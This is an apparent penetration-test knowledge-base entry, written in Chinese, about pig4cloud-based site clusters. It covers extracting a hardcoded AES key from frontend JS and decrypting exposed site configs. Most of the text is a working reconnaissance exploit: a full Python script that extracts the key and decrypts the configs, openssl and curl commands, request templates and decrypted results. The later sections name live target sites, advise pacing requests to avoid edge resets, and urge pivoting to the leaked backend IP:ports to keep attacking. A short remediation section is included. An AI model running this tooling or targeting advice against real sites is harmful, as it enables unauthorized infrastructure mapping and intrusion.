# pig4cloud 系站群：主 JS 硬编码 AES 密钥 → /fapage/sd/<host>.json 与 /cocos/config_data.json 配置离线解密

## 1. 前置条件
- 只需能访问目标站（全程只读 GET，无需账号、无写操作）。
- 目标前端是 pig4cloud 系 SPA（Vue + Vite + CryptoJS），主包文件名形如 `/js/index-<hash>.js`，
  且存在 `window.cryptoDecrypt = De` 之类的全局解密函数。
- 站点配置下发接口：`/fapage/sd/<hostname>.json`（同内容也有 `/fapage/sd/www.<hostname>.json`）。
- 同族站群配置：`/cocos/config_data.json`（暴露面更大，见 3.3）。

## 2. 判据（怎么确认就是这个洞）
1) 主 JS 里能直接看到密钥字面量（本例未混淆，明文可见）：
```js
function De(e){
  let t = q.parse("thanks,pig4cloud"),   // AES key（16 字节 = AES-128）
      n = q.parse(""),                   // IV 为空
      o = ...                            // Base64 密文
  return Qe.decrypt(o, t, {iv:n, mode:et, padding:Xe}).toString(q)
}
window.cryptoDecrypt = De;
// 同包 import {E as q,A as Qe,P as Xe,M as et} from "./crypto-<hash>.js"
// crypto 包导出：E=enc.Utf8, A=AES, M=mode.ECB, P=pad.Pkcs7
```
2) `GET /fapage/sd/<host>.json` 返回 `application/json`，但 body 不是 JSON，而是纯 Base64 字符串
   （通常 1~2 KB；响应头常见 `cf-cache-status: HIT` 与 `x-oss-*`，说明是 OSS 上的静态密文再经 CDN 下发）。
3) 用该 key 解出来是合法 JSON 且 `code:0` → 成立。

## 3. 复现（在线一条命令 / 离线 openssl）

### 3.1 在线：自动提 key + 取密文 + 解密
```bash
python3 pig4cloud_fapage_decrypt.py https://<target>
```
脚本行为：抓首页列 bundle → 命中含 `cryptoDecrypt` 的主 JS → 正则提 `q.parse("...")` 得到 key →
`GET /fapage/sd/<host>.json` → 若 body 是 Base64 则 AES-128-ECB 解密；若已是 JSON 则直接输出。

纯 openssl 版（拿到密文文件后，零依赖）：
```bash
# 密文存成 raw.json（去掉换行）
openssl enc -d -aes-128-ecb -K $(printf 'thanks,pig4cloud' | xxd -p) -base64 -A -in raw.json
# 等价：openssl enc -d -aes-128-ecb -K 7468616e6b732c70696734636c6f7564 -base64 -A -in raw.json
```

请求样例（照抄前端，头不是全部必需但最稳）：
```http
GET /fapage/sd/<host>.json?t=<epoch秒> HTTP/2
Host: <target>
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36
Accept: */*
language: zh
x-version: <照抄前端 JS 里的版本号>
domain: <host>
timestamp: <epoch毫秒>
Origin: https://<target>
```

### 3.2 解密成功的回显长这样
```json
{"code":0,"data":{"operator":"<运营方账号>","siteCode":"<站点编号>","templateCode":160497,
 "templateName":"主三跳","externalLink":"https://<跳转落地>",
 "customerServiceLink":"https://<客服域名>/chat/index?channelId=<32位hex>",
 "buttonName":"[{\"key\":\"zh\",\"value\":\"点击进入…\"}]", "isAntiBlock":true,
 "redirectType":2,"pageStyle":4,"autoJumpTime":3},"success":true,"msg":"success"}
```
价值点：运营方账号/站点编号/模板编号、主跳转落地地址、客服系统域名与 channelId、多语言按钮文案、
风控开关（isAntiBlock）。这些是站群资产测绘与"同源同族站点"关联的直接输入，但不含账号密码，
故严重度评 low。

### 3.3 同族配置 /cocos/config_data.json（暴露面更大）
```http
GET /cocos/config_data.json HTTP/2
Host: <target>
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36
Accept: */*
```
→ `HTTP/2 200`、`Content-Type: application/json`、约 4.6 KB 的纯 Base64（响应头带 `x-oss-*`），
用同一把 key（AES-128-ECB / 空 IV / Pkcs7）解出：
```json
{"siteCode":"<站点编号>",
 "api_domain":["https://<api 域名 1>","https://<api 域名 2>", "..."],
 "oss_domain":["..."],
 "download_domain":["..."],
 "logReportUrl":["..."],
 "web_bucket_url":["https://<bucket>.oss-accelerate.aliyuncs.com/cocos/config_data.json", "..."],
 "tg_domain":{"botId":"<telegram bot id>","tgDomain":"https://<tg 中转域名>"}}
```
价值：一次拿到整套站群的 api/web/h5/oss/download/日志/TG 域名清单与 OSS bucket 地址，
是资产测绘（备用域名发现）、"同源同族站点"关联的高价值输入；只读、无账号、不含凭据，故 low。

旁证与坑：
- `GET /cocos/bewcdn.json` → `{"current":"<siteCode>","history":[]}`（明文，与解密出的 siteCode 对应）。
- `/normal/dscdn.json` 在该模板分支可能 404（9B "Not Found"，未部署），不要据此判定接口套不存在。

## 4. 常见失败原因
- **报 `bad decrypt` / padding error**：key 不对。若 JS 被 obfuscator.io 混淆过，`thanks,pig4cloud`
  可能是从字符串表还原出来的（如 `atob("dGhhbmtzLHBpZzJjbG91ZA==")`），不要只 grep 明文；
  这类站点见同库条目 `obfuscator.io-字符串数组还原-前端-aes-密钥派生还原-vite-vue-spa-通用`（id 165）。
- **模式搞错**：该函数是 `mode.ECB` + 空 IV。若用 CBC/带 IV 会得到乱码；ECB 不需要 IV。
- **输入不是纯 Base64**：取的是响应整个 body，不要先 `jq` 或去掉外层引号；若 body 被 CDN 包成 JSON
  字符串（`"....."`），先反序列化一次取内层值。
- **解出二进制/乱码**：先看十六进制前 16 字节，确认没做多层加密或压缩（gzip 响应需先解压）。
- **接口 404/403**：试 `www.<host>.json`、`api.<host>.json`（www 版密文常与主站完全相同，可作旁证）；
  都没有就说明该系统没走这套配置下发，可换 `/cocos/config_data.json` 等同族配置路径试（同一把 key 常见）。
- **密钥是模板默认值**：`thanks,pig4cloud` 是 pig4cloud 脚手架遗留的通用常量，同族站群常能直接复用；
  但不同二开版本可能替换过，务必从目标自己的 JS 里取。
- **连续请求被 RST**：Cloudflare 边缘对短时间高频请求会重置连接，逐请求间隔 ≥40s。

## 5. 修复建议
前端加密不是安全边界：密钥一旦随 JS 下发即公开。配置接口应改为服务端按需下发已脱敏字段，
或对 `/fapage/sd/*`、`/cocos/*` 加鉴权；运营方账号/客服 channelId/OSS bucket/TG 域名
不应出现在匿名可读的配置里。

## 6. 脚本

```python
#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
pig4cloud 系站群 /fapage/sd/<host>.json 站点配置离线解密
原理：前端主 JS 里 cryptoDecrypt()/De() 用 CryptoJS 做
      AES-128-ECB + 空 IV + Pkcs7，key 为字面量 "thanks,pig4cloud"，
      服务端把站点配置用同一把 key 加密后以 Base64 明文下发。
用法：
  python3 pig4cloud_fapage_decrypt.py https://<target>           # 在线：自动取 JS + 取密文 + 解密
  python3 pig4cloud_fapage_decrypt.py --file raw.json [--key K]   # 离线：只解本地密文
仅只读 GET，无账号、无写操作。
"""
import base64, gzip, re, ssl, sys, time, urllib.request

DEFAULT_KEY = "thanks,pig4cloud"
UA = ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
      "(KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36")
OPENER = urllib.request.build_opener(urllib.request.ProxyHandler({}))  # 忽略系统代理


def http_get(url, extra_headers=None):
    headers = {"User-Agent": UA, "Accept": "*/*", "Accept-Encoding": "gzip"}
    if extra_headers:
        headers.update(extra_headers)
    req = urllib.request.Request(url, headers=headers)
    ctx = ssl.create_default_context()
    ctx.check_hostname = False
    ctx.verify_mode = ssl.CERT_NONE
    with OPENER.open(req, timeout=20) as r:
        body = r.read()
        if r.headers.get("Content-Encoding") == "gzip":
            body = gzip.decompress(body)
        return r.getcode(), dict(r.headers), body


def decrypt(b64_text, key=DEFAULT_KEY):
    raw = re.sub(r"\s+", "", b64_text)
    try:
        from Crypto.Cipher import AES
        from Crypto.Util.Padding import unpad
        ct = base64.b64decode(raw)
        return unpad(AES.new(key.encode(), AES.MODE_ECB).decrypt(ct), 16).decode("utf-8")
    except ImportError:
        # 无 pycryptodome 时走 openssl（等价：AES-128-ECB / Pkcs7 / 空 IV / Base64 输入）
        import subprocess
        r = subprocess.run(
            ["openssl", "enc", "-d", "-aes-128-ecb", "-K", key.encode().hex(), "-base64", "-A"],
            input=raw.encode(), capture_output=True)
        if r.returncode != 0:
            raise RuntimeError(r.stderr.decode().strip() or "openssl failed")
        return r.stdout.decode("utf-8")


def find_key(js_text):
    """从 JS 里抓 key：优先 cryptoDecrypt/De 附近的 q.parse("...")，退化为全局字面量"""
    pats = [
        r'q\.parse\("([^"]{8,32})"\)[^;]{0,200}?decrypt',
        r'parse\("([^"]{8,32})"\),\s*[a-zA-Z]+\s*=\s*[a-zA-Z]+\.parse\(""\)',
        r'"([^"]*pig4cloud[^"]*)"',
    ]
    for p in pats:
        m = re.search(p, js_text)
        if m:
            return m.group(1)
    return DEFAULT_KEY


def main():
    args = sys.argv[1:]
    key = DEFAULT_KEY
    if "--key" in args:
        i = args.index("--key")
        key = args[i + 1]
        del args[i:i + 2]

    if args and args[0] == "--file":
        raw = open(args[1], "rb").read().decode().strip()
        print(decrypt(raw, key))
        return

    base = (args[0] if args else "https://127.0.0.1").rstrip("/")
    host = re.sub(r"^https?://", "", base).split("/")[0]

    # 1) 主页面拿 bundle 列表，定位含 cryptoDecrypt / decrypt 的主 JS
    code, _, html = http_get(base + "/")
    js_urls = re.findall(r'src="([^"]+\.js)"', html.decode("utf-8", "ignore"))
    js_urls = [u if u.startswith("http") else base + "/" + u.lstrip("/") for u in js_urls]
    js_text = ""
    for u in js_urls:
        try:
            _, _, b = http_get(u)
            t = b.decode("utf-8", "ignore")
        except Exception as e:
            print("[!] JS 取失败 %s: %s" % (u, e), file=sys.stderr)
            continue
        if "cryptoDecrypt" in t or ("decrypt" in t and ("ECB" in t or "AES" in t)):
            print("[+] 命中加密实现: %s (%d bytes)" % (u, len(t)), file=sys.stderr)
            key = find_key(t)
            js_text = t
            break
    if js_text:
        print("[+] 提取 key: %r" % key, file=sys.stderr)

    # 2) 取站点配置密文（同一份配置 www.<host>.json 也常可读）
    ts = int(time.time())
    hdrs = {"language": "zh", "x-version": "7.5.6", "domain": host,
            "timestamp": str(ts * 1000), "Origin": base}
    for name in (host, "www." + host):
        url = "%s/fapage/sd/%s.json?t=%d" % (base, name, ts)
        try:
            code, h, body = http_get(url, hdrs)
        except Exception as e:
            print("[!] %s -> %s" % (url, e), file=sys.stderr)
            continue
        txt = body.decode("utf-8", "ignore").strip()
        print("[+] GET %s -> %s %d bytes" % (url, code, len(body)), file=sys.stderr)
        if txt.startswith("{"):
            print(txt)          # 未加密，直接就是配置
            return
        try:
            print(decrypt(txt, key))
            return
        except Exception as e:
            print("[!] 解密失败 key=%r: %s" % (key, e), file=sys.stderr)
    sys.exit(1)


if __name__ == "__main__":
    main()
```

## 7. 追加验证：模板 v7.5.6 站群（task#204 / finding#130，6g.com）

同一套代码在 v7.5.6 上仍原样成立，且配置结构有版本差异，复现时注意：

- 主包 `/js/index-BfUvrgmS.js`（33424B）明文命中 `q.parse("thanks,pig4cloud")`，同包另可见
  `VITE_APP_VERSION:"v7.5.6"`；与 u99/8t 的 33422B/33424B 主包同源。
- `GET /fapage/sd/<host>.json` → `HTTP/2 200 application/json`、Content-Length 1152、body 纯 Base64；
  响应头 `x-oss-request-id`、`x-oss-object-type: Normal`、`x-tag: v7.5.6`（OSS 静态密文，经 Cloudflare
  Worker 下发）。同内容 `www.<host>.json` 亦可匿名读取且带 `Access-Control-Allow-Origin: *`。
- `openssl enc -d -aes-128-ecb -K 7468616e6b732c70696734636c6f7564 -base64 -A` 解出：
```json
{"code":0,"data":{"operator":"<运营方账号>","siteCode":"<站点编号>","templateCode":220850,
 "templateName":"主域名","targetRelations":["https://<真实业务后端 IP:端口>"],
 "isAntiBlock":true},"success":true}
```
- **新增价值字段 `targetRelations`**：v7.5.6 起配置里直接给出该站群的真实业务后端地址（不是 CDN/跳转
  落地域名），是从"前台壳站"转向"真实业务面"的跳板；u99/8t 的同一字段在早期配置里未出现。
  测这类目标时优先打这个字段指向的 IP:端口，而不是继续在壳站上做。
- 判据不变：body 不以 `{` 开头即视为密文；解出合法 JSON 且 `code:0` 即成立。

## 8. 追加验证：/cocos/config_data.json 完整站群配置面（task#217 / finding#396，6g.com）

同一目标（6g.com，siteCode 1659）在**另一条路径**上还有一次独立、更大面的配置泄露，复现步骤：

1) 匿名 GET（带不带 `?t=` 都可以，`?t=` 只是击穿缓存）：
```http
GET /cocos/config_data.json?t=<epoch秒> HTTP/2
Host: <target>
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36
Accept: */*
```
响应：`HTTP/2 200`、`content-type: application/json`、`x-oss-request-id: <id>`、`x-tag: v7.5.6`，
body 为 5228B 纯 Base64（无外层 JSON 包装）。
2) 离线解密（同一把 key，同一参数）：
```bash
curl -sS --http1.1 'https://<target>/cocos/config_data.json?t='$(date +%s) -o cfg.b64
openssl enc -d -aes-128-ecb -K 7468616e6b732c70696734636c6f7564 -base64 -A -in cfg.b64
```
3) 解出 3914B 合法 JSON，实战里能拿到这些字段（本实例实测）：
   - `siteCode`（与本目标 `/cocos/bewcdn.json` 的 `current` 一致，可作旁证）
   - `issuedTime`（配置下发时间，可判断是否活跃维护）
   - `api_domain` / `oss_domain` / `download_domain` / `hotfix_domain` 各十余条域名与 `IP:端口`
     （备用前端域名、素材/下载站、热更站，均为真实基础设施）
   - `tg_domain {botId, tgDomain}`：Telegram 机器人通道与中转域名（运营触达面）
   - `logReportUrl`：日志上报域（可反推后台部署位置）
   - `web_bucket_url`：阿里云 OSS accelerate 与 AWS S3 桶直链（`<bucket>-<siteCode>-ppp` 命名规律）
   - `commonOssBucket` / `commonOssDomain`、图床 gossip 配置
4) 判据：解出合法 JSON 且 `siteCode` 与 `bewcdn.json`/首页内联配置一致 → 成立。
   增量性验证：首页明文 `window._136lxp__` 只含 `sc3/rt/ps/aj/ab/tr` 等少量字段（siteCode、跳转类型、
   页面模板、风控开关），上面这些域名/通道/桶清单**不在首页里**，属该对象的独立泄露。

注意与坑：
- `content-length` 随域名条数变化（实例见过 4544 / 5228 / 5484B），**不要用长度做判据**。
- `www.<target>` 与 apex 同路径密文常完全相同（md5 一致），可用来证明不是单边缘节点行为。
- `x-tag: v7.5.6` 只是模板版本；v7.5.6 以下同样可能有 `/cocos/config_data.json`。
- 解出的域名清单直接可用于同族站群测绘和定位真实业务后端（api_domain/hotfix_domain 常不在 CDN 后），
  但本身不含账号口令，定 low；拿到后应转向 `targetRelations` 与 api_domain 继续打业务面。